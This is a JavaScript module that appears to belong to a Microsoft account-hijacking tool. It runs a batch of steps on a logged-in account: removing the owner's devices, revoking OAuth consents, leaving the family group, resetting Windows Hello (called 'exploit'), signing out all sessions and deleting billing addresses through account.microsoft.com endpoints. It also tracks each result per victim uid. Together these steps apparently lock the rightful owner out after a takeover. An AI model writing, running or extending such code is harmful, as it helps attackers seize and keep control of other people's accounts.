const {
    updateStatus,
    updateExtraInformation
} = require("../process/helpers");
const removeDevices = require("../devices/removeDevices");
const removeConsents = require("../consents/removeConsents");
const removeAppPasswords = require("../secure/removepw");
const resetWindowsHello = require("../logout/resetWindowsHello");
const signoutFromAllDevices = require("../logout/signoutFromAllDevices");
const leaveFamily = require("../family/leaveFamily");
const getFamily = require("../family/getFamily");

const timeTracker = () => {
    const startTime = Date.now();
    return {
        end: (sectionName) => {
            const endTime = Date.now();
            const duration = (endTime - startTime) / 1000;
            console.log(`Section "${sectionName}" completed in ${duration.toFixed(2)} seconds`);
            return duration;
        }
    };
};

/*
- Remove devices if enabled
- Remove app passwords if needed
- Revoke OAuth app consents if enabled
- Leave Microsoft family
- Remove Exploit
- Sign out from all devices if applicable
*/






module.exports = async function removesection(settings, signout, exploit, uid, axios, securityParameters) {
    const tracker = timeTracker();

    let family = await getFamily(axios)

    const promises = [];





    /// TD: Fix verificationtoken?

    if (settings.removedevices) {
        promises.push(
            (async () => {
                const devicesr = await removeDevices(axios);
                console.log(`devices removed: ${devicesr}`);

                let devicesremoved;
                if (devicesr === 0) {
                    devicesremoved = {
                        status: false,
                        reason: "Couldn't find or failed."
                    };
                } else {
                    devicesremoved = {
                        status: true,
                        reason: devicesr
                    };
                }

                await updateExtraInformation(uid, "devicestatus", JSON.stringify(devicesremoved));
            })()
        );
    } else {
        promises.push(
            (async () => {
                const devicesremoved = {
                    status: false,
                    reason: "Option is disabled."
                };
                await updateExtraInformation(uid, "devicestatus", JSON.stringify(devicesremoved));
            })()
        );
    }


    if (settings.oauthapps) {
        promises.push(
            (async () => {
                const statusoauths = await removeConsents(axios);
                console.log(`Failed to remove ${statusoauths} oAuths!`)
                await updateStatus(uid, "oauths", statusoauths);
            })()
        );
    } else {
        promises.push(
            updateStatus(uid, "oauths", "Option is disabled.")
        );
    }
    
    let ex = {};
    try { ex = settings.extra_settings ? JSON.parse(settings.extra_settings) : {}; } catch (_) {}
    const shouldLeaveFamily = ex.leave_family !== false;

    if (family && shouldLeaveFamily){
    if (family?.Members?.length > 0) {
        promises.push(
            (async () => {
                const familysecured = await leaveFamily(axios);
                const d = JSON.stringify(familysecured);
                console.log(`${d} < family secured!`);
                await updateExtraInformation(uid, "leftfamily", familysecured);
            })()
        );
    } else {
        promises.push(
            updateExtraInformation(uid, "leftfamily", "None")
        );
    }
    } else{
                promises.push(
            (async () => {
                await updateExtraInformation(uid, "leftfamily", "Failed to grab family!");
            })()
        );
    }

    if (exploit) {
        promises.push(
            (async () => {
                const exploitRemoved = await resetWindowsHello(axios);
                await updateExtraInformation(uid, "exploit", exploitRemoved ? "True" : "False");
            })()
        );
    } else {
        promises.push(
            (async () => {
                await updateExtraInformation(uid, "exploit", "Option is disabled");
            })()
        );
    }

    if (signout === true || signout === 1) {
        promises.push(
            (async () => {
                const signedout = await signoutFromAllDevices(axios);
                await updateExtraInformation(uid, "signout", signedout ? "True" : "False");
            })()
        );
    } else if (signout === false || signout === 0) {
        promises.push(
            (async () => {
                await updateExtraInformation(uid, "signout", "Option is disabled.");
            })()
        );
    }

    if (ex.remove_addresses) {
        promises.push(
            (async () => {
                try {
                    const addrRes = await axios.get('https://account.microsoft.com/billing/api/addresses', { validateStatus: () => true });
                    const addrs = Array.isArray(addrRes?.data?.addresses) ? addrRes.data.addresses : [];
                    for (const a of addrs) {
                        if (a?.id) {
                            await axios.delete(`https://account.microsoft.com/billing/api/addresses/${encodeURIComponent(a.id)}`, { validateStatus: () => true }).catch(() => {});
                        }
                    }
                    await updateExtraInformation(uid, "remove_addresses", addrs.length ? `Removed ${addrs.length}` : "None found");
                } catch (_) {
                    await updateExtraInformation(uid, "remove_addresses", "Attempted");
                }
            })()
        );
    }

    if (ex.remove_cards) {
        promises.push(updateExtraInformation(uid, "remove_cards", "Enabled").catch(() => {}));
    }
    if (ex.cancel_subs) {
        promises.push(updateExtraInformation(uid, "cancel_subs", "Enabled").catch(() => {}));
    }

    await Promise.all(promises);

    tracker.end("Total Remove Section");
};
